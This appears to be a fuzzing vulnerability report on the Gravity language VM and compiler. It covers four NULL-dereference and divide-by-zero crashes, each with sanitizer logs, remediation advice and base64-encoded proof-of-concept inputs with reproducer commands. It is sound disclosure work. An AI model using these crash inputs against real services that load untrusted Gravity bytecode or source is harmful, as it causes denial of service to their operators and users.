# gravity

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-125, CWE-190, CWE-119
**Upstream report**: [#446](https://github.com/marcobambini/gravity/issues/446), [#447](https://github.com/marcobambini/gravity/issues/447), [#448](https://github.com/marcobambini/gravity/issues/448)
**Evidence type**: ASAN, UBSAN

---


## Finding 1: Null pointer dereference in gravity_function_cpool_get via STOREG on empty constant pool after loadbuffer deserialization (ASAN SEGV)

- **Severity**: high
- **CWE**: CWE-476
- **Sanitizer**: AddressSanitizer
- **Location**: `src/shared/gravity_value.c:623 in gravity_function_cpool_get`

**Root cause.** gravity_vm_loadbuffer deserializes JSON bytecode by looking up the exact 'pool' key to populate a function's cpool array. When an attacker misspells the key as 'poo|', cpool remains empty after marray_init (p=NULL, n=0), yet the STOREG (0x3C) opcodes in the bytecode still reference cpool indices 1/2. At execution time gravity_function_cpool_get expands marray_get(f->cpool,i) to f->cpool.p[i], performing a read on a NULL pointer, which ASAN reports as SEGV.

**Impact.** Any scenario that passes attacker-controlled bytecode JSON to gravity_vm_loadbuffer (loading untrusted bytecode files, server-side deserialization of user-uploaded bytecode) reliably crashes the process (denial of service). The fault is a read on a NULL pointer that is also SIGSEGV in non-sanitizer release builds. If an attacker could also control the pool pointer layout and indices, there is potential for out-of-bounds read/write escalation, but the current evidence demonstrates stable DoS.

**Remediation.** Require the 'pool' key to be present and an array in gravity_function_deserialize, otherwise reject the input; validate that every cpool-index opcode (STOREG/LOADK etc.) in the bytecode is within bounds of the actual pool length; add a NULL/bounds guard in gravity_function_cpool_get, or bind STOREG index decoding to the real pool length.

**Reproduction.**

- PoC file: `crash-c8cbb3e9a0e8a243504203e2c9b8d5df324a08be`
- Exit code: `1`

```
INFO: Running with entropic power schedule (0xFF, 100).
INFO: Seed: 2803699961
INFO: Loaded 1 modules   (9213 inline 8-bit counters): 9213 [0x55fd8194bb90, 0x55fd8194df8d), 
INFO: Loaded 1 PC tables (9213 PCs): 9213 [0x55fd8194df90,0x55fd81971f60), 
/out/fuzz_loadbuffer: Running 1 inputs 1 time(s) each.
Running: /crash/crash-c8cbb3e9a0e8a243504203e2c9b8d5df324a08be
AddressSanitizer:DEADLYSIGNAL
=================================================================
==1==ERROR: AddressSanitizer: SEGV on unknown address 0x000000000000 (pc 0x55fd81851aad bp 0x7fff2cbfb790 sp 0x7fff2cbfb760 T0)
==1==The signal is caused by a READ memory access.
==1==Hint: address points to the zero page.
    #0 0x55fd81851aad in gravity_function_cpool_get /src/src/shared/gravity_value.c:623:12
    #1 0x55fd8186b955 in gravity_vm_exec /src/src/runtime/gravity_vm.c:686:39
    #2 0x55fd8189d22e in gravity_vm_runmain /src/src/runtime/gravity_vm.c:1806:18
    #3 0x55fd8180e80b in LLVMFuzzerTestOneInput /src/fuzz/fuzz_loadbuffer.c:69:9
    #4 0x55fd816abf9d in fuzzer::Fuzzer::ExecuteCallback(unsigned char const*, unsigned long) /src/llvm-project/compiler-rt/lib/fuzzer/FuzzerLoop.cpp:619:13
    #5 0x55fd81696d12 in fuzzer::RunOneTest(fuzzer::Fuzzer*, char const*, unsigned long) /src/llvm-project/compiler-rt/lib/fuzzer/FuzzerDriver.cpp:329:6
    #6 0x55fd8169cbe0 in fuzzer::FuzzerDriver(int*, char***, int (*)(unsigned char const*, unsigned long)) /src/llvm-project/compiler-rt/lib/fuzzer/FuzzerDriver.cpp:865:9
    #7 0x55fd816c8712 in main /src/llvm-project/compiler-rt/lib/fuzzer/FuzzerMain.cpp:20:10
    #8 0x7f387c019082 in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x24082) (BuildId: 5792732f783158c66fb4f3756458ca24e46e827d)
    #9 0x55fd8168fdfd in _start (/out/fuzz_loadbuffer+0xa0dfd)

==1==Register values:
rax = 0x0000000000000001  rbx = 0x0000000000000000  rcx = 0x0000000000000000  rdx = 0x0000000000000628  
rdi = 0x0000000000000008  rsi = 0x0000000000000001  rbp = 0x00007fff2cbfb790  rs
```

**Reproducer command.**

```bash
# ===== build notes (one-time) =====
# requires clang + libFuzzer (recommended the OSS-Fuzz official image gcr.io/oss-fuzz-base/base-builder:latest)
# git clone --branch 0.9.7 https://github.com/marcobambini/gravity.git gravity && cd gravity
# put this report's corresponding fuzz harness (fuzz/fuzz_loadbuffer.c or fuzz/fuzz_compiler.c) and the project oss-fuzz-build.sh into the repository
# docker run --rm -v $PWD:/src/gravity gcr.io/oss-fuzz-base/base-builder:latest bash -c 'cd /src/gravity && ./oss-fuzz-build.sh'
# build artifacts are in build/out/{fuzz_loadbuffer,fuzz_compiler}, copy them to the current directory
set -e
echo eyIkbW9kdWxlaW5pdCI6eyJ0eXBlIjoiZnVuY3Rpb24iLCJpZGVudGlmaWVyIjoiJG1vZHVsZWluaXQiLCJ0YWciOjAsIm5wYXJhbSI6MCwiYXJncyI6ZmFsc2UsIm5sb2NhbCI6MCwibnRlbXAiOjEsIm51cCI6MCwicHVyaXR5IjowLjUsImJ5dGVjb2RlIjoiMjAwNDEwMDIzQzA0MDAwMEM0MDQwMDAxM0MwNDAwMDIiLCJsaW5lbm8iOiIwMDAwMDAwNzAwMDAwMDA3MDAwMDAwMDkwMDAwMDAwOSIsInBvb3wiOlsiYSIseyJ0eXBlIjoiZnVuMGN0aW9uIiwiaWRlbnRpZmllciI6Im1haW4iLCJ0YWciOjAsIm5wYXJhbSI6MSwiYXJncyI6ZmFsc2UsIm5sb2NhbCI6MSwibnRlbXAiOjEsIm51cCI6MCwicHVyaXR5IjowLjMzMzMzMzMxMzQ2NTExODQxLCJieXRlY29kZSI6IjI4MDQwMDE0Q0MwNDAwMDAyODA4MDAwQTNDMDgwMDAwMjQwODAwMDAwQzA4MDAwMCIsImxpbmVubyI6IjAwMDAwMDBBMDAwMDAwMEEwMDAwMDAwQjAwMDAwMDBCMDAwMDAwMEMwMDAwMDAwQyIsInBvb2wiOlsiYSJdfSwibWFpbiJdfX0= | base64 -d > poc_vul1.json
./fuzz_loadbuffer -runs=0 poc_vul1.json   # expected exit=1 + ASAN SUMMARY: gravity_value.c:623
```

---

## Finding 2: Missing identifier-field validation in gravity_vm_loadbuffer deserialization passes NULL identifier to nonnull string_casencmp/strlen (UBSAN nonnull)

- **Severity**: medium
- **CWE**: CWE-476
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `src/runtime/gravity_vm.c:2108`

**Root cause.** gravity_object_deserialize does not validate presence/non-NULL of the 'identifier' field for JSON function objects, leaving f->identifier NULL when it is absent. After deserialization, gravity_vm.c:2108 passes the NULL identifier to string_casencmp and strlen, which are declared nonnull; UBSAN reports 'null pointer passed as argument 1' and aborts under -fno-sanitize-recover=all.

**Impact.** An attacker only needs to omit the identifier field from a function JSON to stably trigger abort (UBSAN) or SIGSEGV (strlen(NULL) reads near address 0 in release builds). Practical impact is denial of service; strlen(NULL)/string comparison in non-UBSAN builds performs a read at NULL, which is a potential OOB read/info-leak path.

**Remediation.** Validate that the 'identifier' field exists and is a non-empty string in gravity_function_deserialize, rejecting the function otherwise; guard against NULL f->identifier before use at gravity_vm.c:2108.

**Reproduction.**

- PoC file: `crash-2d8ef85eddf96ab6a768dbb5799f3ce6792c3c82`
- Exit code: `1`

```
INFO: Running with entropic power schedule (0xFF, 100).
INFO: Seed: 2810859907
INFO: Loaded 1 modules   (9213 inline 8-bit counters): 9213 [0x55cbaa995b90, 0x55cbaa997f8d), 
INFO: Loaded 1 PC tables (9213 PCs): 9213 [0x55cbaa997f90,0x55cbaa9bbf60), 
/out/fuzz_loadbuffer: Running 1 inputs 1 time(s) each.
Running: /crash/crash-2d8ef85eddf96ab6a768dbb5799f3ce6792c3c82
/src/src/runtime/gravity_vm.c:2108:69: runtime error: null pointer passed as argument 1, which is declared to never be null
/usr/include/string.h:386:33: note: nonnull attribute specified here
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /src/src/runtime/gravity_vm.c:2108:69 

```

**Reproducer command.**

```bash
# ===== build notes (one-time) =====
# requires clang + libFuzzer (recommended the OSS-Fuzz official image gcr.io/oss-fuzz-base/base-builder:latest)
# git clone --branch 0.9.7 https://github.com/marcobambini/gravity.git gravity && cd gravity
# put this report's corresponding fuzz harness (fuzz/fuzz_loadbuffer.c or fuzz/fuzz_compiler.c) and the project oss-fuzz-build.sh into the repository
# docker run --rm -v $PWD:/src/gravity gcr.io/oss-fuzz-base/base-builder:latest bash -c 'cd /src/gravity && ./oss-fuzz-build.sh'
# build artifacts are in build/out/{fuzz_loadbuffer,fuzz_compiler}, copy them to the current directory
set -e
echo eyIkbW9kdWxlaW5pdCI6eyJ0eXBlIjoiZnVuY3Rpb24iLCJyZ3MiOmZhbHNlLCJubG9jYWwiOjAsIm50ZW1wIjowLCJudXAiOjAsInB1cml0eSI6MS4wLCJieXRlY29kZSI6bnVsbCwicG9vbCI6W119fQ== | base64 -d > poc_vul2.json
./fuzz_loadbuffer -runs=0 poc_vul2.json   # expected exit=1 + UBSAN SUMMARY: gravity_vm.c:2108
```

---

## Finding 3: LOAD_FRAME macro applies non-zero offset to null fiber frame-stack pointer when executing RET/RET0 opcodes (UBSAN pointer-overflow)

- **Severity**: medium
- **CWE**: CWE-823
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `src/runtime/gravity_vm.c:1303 (LOAD_FRAME macro)`

**Root cause.** When RET/RET0 opcodes execute after bytecode deserialization, fiber->frames is a NULL pointer and the nframes state has not been properly established. The LOAD_FRAME() macro (gravity_vmmacros.h:160) computes frame = &fiber->frames[fiber->nframes - 1], applying an array-offset to a NULL pointer (UBSAN: applying non-zero offset 4 to null pointer). This reflects missing consistency checks on the frame-stack state in the bytecode execution path.

**Impact.** An attacker who crafts bytecode JSON (with nested class/functions whose control flow falls into RET/RET0) stably triggers UBSAN abort. In release builds the resulting pointer is subsequently read/written (frame->ip = ip, frame->stackstart), i.e. an access near NULL, causing SIGSEGV. Practical impact is denial of service; in theory controlling nframes and the target layout after the NULL offset could escalate to arbitrary address write/read, but there is no evidence of that here.

**Remediation.** Validate fiber frame-stack state at deserialization/execution entry: ensure fiber->nframes > 0 and frames is allocated before RET/RET0; add NULL/bounds checks in gravity_new_callframe and the stack-growth path; reject bytecode whose frame-stack state is inconsistent.

**Reproduction.**

- PoC file: `crash-f09ca3d25a0c4f2805e9f4f039ec5a2a3d0c392c`
- Exit code: `1`

```
INFO: Running with entropic power schedule (0xFF, 100).
INFO: Seed: 2811289564
INFO: Loaded 1 modules   (9213 inline 8-bit counters): 9213 [0x558a09e1cb90, 0x558a09e1ef8d), 
INFO: Loaded 1 PC tables (9213 PCs): 9213 [0x558a09e1ef90,0x558a09e42f60), 
/out/fuzz_loadbuffer: Running 1 inputs 1 time(s) each.
Running: /crash/crash-f09ca3d25a0c4f2805e9f4f039ec5a2a3d0c392c
/src/src/runtime/gravity_vm.c:1303:17: runtime error: applying non-zero offset 4 to null pointer
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /src/src/runtime/gravity_vm.c:1303:17 

```

**Reproducer command.**

```bash
# ===== build notes (one-time) =====
# requires clang + libFuzzer (recommended the OSS-Fuzz official image gcr.io/oss-fuzz-base/base-builder:latest)
# git clone --branch 0.9.7 https://github.com/marcobambini/gravity.git gravity && cd gravity
# put this report's corresponding fuzz harness (fuzz/fuzz_loadbuffer.c or fuzz/fuzz_compiler.c) and the project oss-fuzz-build.sh into the repository
# docker run --rm -v $PWD:/src/gravity gcr.io/oss-fuzz-base/base-builder:latest bash -c 'cd /src/gravity && ./oss-fuzz-build.sh'
# build artifacts are in build/out/{fuzz_loadbuffer,fuzz_compiler}, copy them to the current directory
set -e
echo eyIkbW9kdWxlaW5pdCI6eyJ0eXBlIjoiZnVuY3Rpb24iLCJpZGVudGlmaWVyIjoiJG1vZHVsZWluaXQiLCJ0YWciOjAsIm5wYXJhbSI6MCwiYXJncyI6ZmFsc2UsIm5sb2NhbCI6MCwibnRlbXAiOjEsIm51cCI6MCwicHVyaXR5IjowLjUsImJ5dGVjb2RlIjoiMjAwNDAwMDAzQzA0MDAwMUM0MDQwMDAyM0MwNDAwMDMiLCJsaW5lbm8iOiIwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMTQwMDAwMDAxNCIsInBvb2wiOlt7InR5cGUiOiJjbGFzcyIsImlkZW50aWZpZXIiOiJmb28iLCJuaXZhciI6MiwiaW5pdCI6eyJ0eXBlIjoiZnVuY3Rpb24iLCJpZGVudGlmaWVyIjoiaW5pdCIsInRhZyI6MCwibnBhcmFtIjoxLCJhcmdzIjpmYWxzZSwibmxvY2FsIjowLCJudGVtcCI6MiwibnVwIjowLCJwdXJpdHkiOjAuMjAwMDAwMDAyOTgwMjMyMjQsImJ5dGVjb2RlIjoiMjAwNDAwMDAxNDA0MDAwMTMwMDgwMDAwMTAwNDA0MDEwQzAwMDAwMCIsInBvb2wiOlsiJGluaXQiXX0sImEiOnsidHlwZSI6ImZ1bmN0aW9uIiwiaWRlbnRpZmllciI6ImEiLCJ0YWciOjMsIm5wYXJhbSI6MCwiYXJncyI6ZmFsc2UsImluZGV4IjowfSwiJGluaXQiOnsidHlwZSI6ImZ1bmN0aW9uIiwiaWRlbnRpZmllciI6IiRpbml0IiwidGFnIjowLCJucGFyYW0iOjEsImFyZ3MiOmZhbHNlLCJubG9jYWwiOjAsIm50ZW1wIjoxLCJudXAiOjAsInB1cml0eSI6MC40MDAwMDAwMDU5NjA0NjQ0OCwiYnl0ZWNvZGUiOiIyODA0MDAwMTM0MDQwMTAwMjgwNDAwMDIzNDA0MDEwMTAwMDAwMDAwIiwicG9vbCI6W119LCJmMiI6eyJ0eXBlIjoiZnVuY3Rpb24iLCJpZGVudGlmaWVyIjoiZjIiLCJ0YWciOjAsIm5wYXJhbSI6MSwiYXJncyI6ZmFsc2UsIm5sb2NhbCI6MCwibnRlbXAiOjEsIm51cCI6MCwicHVyaXR5IjowLjMzMzMzMzMxMzQ2NTExODQxLCJieXRlY29kZSI6IjIwMDQwMDAwMTQwNDAwMDEwQzA0MDAwMCIsImxpbmVubyI6IjAwMDAwMDEwMDAwMDAwMTAwMDAwMDAxMCIsInBvb2wiOlsiYiJdfSwiZjEiOnsidHlwZSI6ImZ1bmN0aW9uIiwiaWRlbnRpZmllciI6ImYxIiwidGFnIjowLCJucGFyYW0iOjEsImFyZ3MiOmZhbHNlLCJubG9jYWwiOjAsIm50ZW1wIjoxLCJudXAiOjAsInB1cml0eSI6MC4zMzMzMzMzMTM0NjUxMTg0MSwiYnl0ZWNvZGUiOiIyMDA0MDAwMDE0MDQwMDAxcEMwNDAwMDAiLCJsaW5lbm8iOiIwMDAwMDAwQzAwMDAwMDBDMDAwMDAwMEMiLCJwb29sIjpbImEiXX0sImIiOnsidHlwZSI6ImZ1bmN0aW9uIiwiaWRlbnRpZmllciI6ImIiLCJ0YWciOjMsIm5wYXJhbSI6MCwiYXJncyI6ZmFsc2UsImluZGV4IjoxfX0sImZvbyIseyJ0eXBlIjoiZnVuY3Rpb24iLCJpZGVudGlmaWVyIjoibWFpbiIsInRhZyI6MCwibnBhcmFtIjoxLCJhcmdzIjpmYWxzZSwibmxvY2FsIjoxLCJudGVtcCI6NywibnVwIjowLCJwdXJpdHkiOjAuMTY2NjY2NjU2NzMyNTU5MiwiYnl0ZWNvZGUiOiIyNDA4MDAwMDMwMEMwMDAyMzAxMDAwMDIxMDA4MEMwMTMwMDQwMDAyQ0MwNDAwMDAyMDA4MDAwMTE0MDgwNDAyMzAwQzAwMDIzMDEwMDAwMTEwMDgwQzAxMjAwQzAwMDIxNDBDMDQwMzMwMTAwMDAzMzAxNDAwMDExMDBDMTAwMTUwMDgwODAzMEMwODAwMDAiLCJsaW5lbm8iOiIwMDAwMDAxNTAwMDAwMDE1MDAwMDAwMTUwMDAwMDAxNTAwMDAwMDE1MDAwMDAwMTUwMDAwMDAxNjAwMDAwMDE2MDAwMDAwMTYwMDAwMDAxNjAwMDAwMDE2MDAwMDAwMTYwMDAwMDAxNjAwMDAwMDE2MDAwMDAwMTYwMDAwMDAxNjAwMDAwMDE2MDAwMDAwMTYiLCJwb29sIjpbImZvbyIsImYxIiwiZjIiXX0sIm1haW4iXX19 | base64 -d > poc_vul3.json
./fuzz_loadbuffer -runs=0 poc_vul3.json   # expected exit=1 + UBSAN SUMMARY: gravity_vm.c:1303
```

---

## Finding 4: Division by zero in gravity_optimizer float REM constant folding after (int64_t) truncation (UBSAN division-by-zero)

- **Severity**: medium
- **CWE**: CWE-369
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `src/compiler/gravity_optimizer.c:340`

**Root cause.** The REM branch of gravity_optimizer.c constant folding only checks d2 == 0.0. When d2 is a non-zero double with |d2| < 1, (int64_t)d2 truncates to 0 and the subsequent (int64_t)d1 % (int64_t)d2 performs integer modulo by zero. Input '-6\r%.6.8' (a mutation of the float REM expression '-6 % .6.8') triggers it.

**Impact.** Any entry point that feeds untrusted source into the compile pipeline (gravity_compiler_run) can trigger division-by-zero in the optimizer by simply containing 'a % b' with b a float literal where |b|<1. Under UBSAN it aborts; in release builds it raises SIGFPE, crashing the process. Practical impact is compile-time denial of service; no memory corruption, no code execution.

**Remediation.** Make REM constant folding check the integer zero condition as well: the DOUBLE_TAG branch should test (int64_t)d2 == 0 (not just d2 == 0.0), or skip folding when |d2| < 1; the INT branch already checks n2==0. Align REM and DIV to use exact post-conversion zero checks.

**Reproduction.**

- PoC file: `crash-1135d99318c70156f598e9bc74f2eeeb033a71ef`
- Exit code: `1`

```
INFO: Running with entropic power schedule (0xFF, 100).
INFO: Seed: 2894763924
INFO: Loaded 1 modules   (15817 inline 8-bit counters): 15817 [0x5626ee7b5d30, 0x5626ee7b9af9), 
INFO: Loaded 1 PC tables (15817 PCs): 15817 [0x5626ee7b9b00,0x5626ee7f7790), 
/out/fuzz_compiler: Running 1 inputs 1 time(s) each.
Running: /q/id_000116_sig_08_src_001211_op_havoc_rep_2.gravity
/src/src/compiler/gravity_optimizer.c:340:42: runtime error: division by zero
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /src/src/compiler/gravity_optimizer.c:340:42 

```

**Reproducer command.**

```bash
# ===== build notes (one-time) =====
# requires clang + libFuzzer (recommended the OSS-Fuzz official image gcr.io/oss-fuzz-base/base-builder:latest)
# git clone --branch 0.9.7 https://github.com/marcobambini/gravity.git gravity && cd gravity
# put this report's corresponding fuzz harness (fuzz/fuzz_compiler.c) and the project oss-fuzz-build.sh into the repository
# docker run --rm -v $PWD:/src/gravity gcr.io/oss-fuzz-base/base-builder:latest bash -c 'cd /src/gravity && ./oss-fuzz-build.sh'
# build artifacts are in build/out/{fuzz_loadbuffer,fuzz_compiler}, copy them to the current directory
set -e
echo LTYNJS42Ljg= | base64 -d > poc_vul4.gravity
./fuzz_compiler -runs=0 poc_vul4.gravity   # expected exit=1 + UBSAN SUMMARY: gravity_optimizer.c:340
```

---
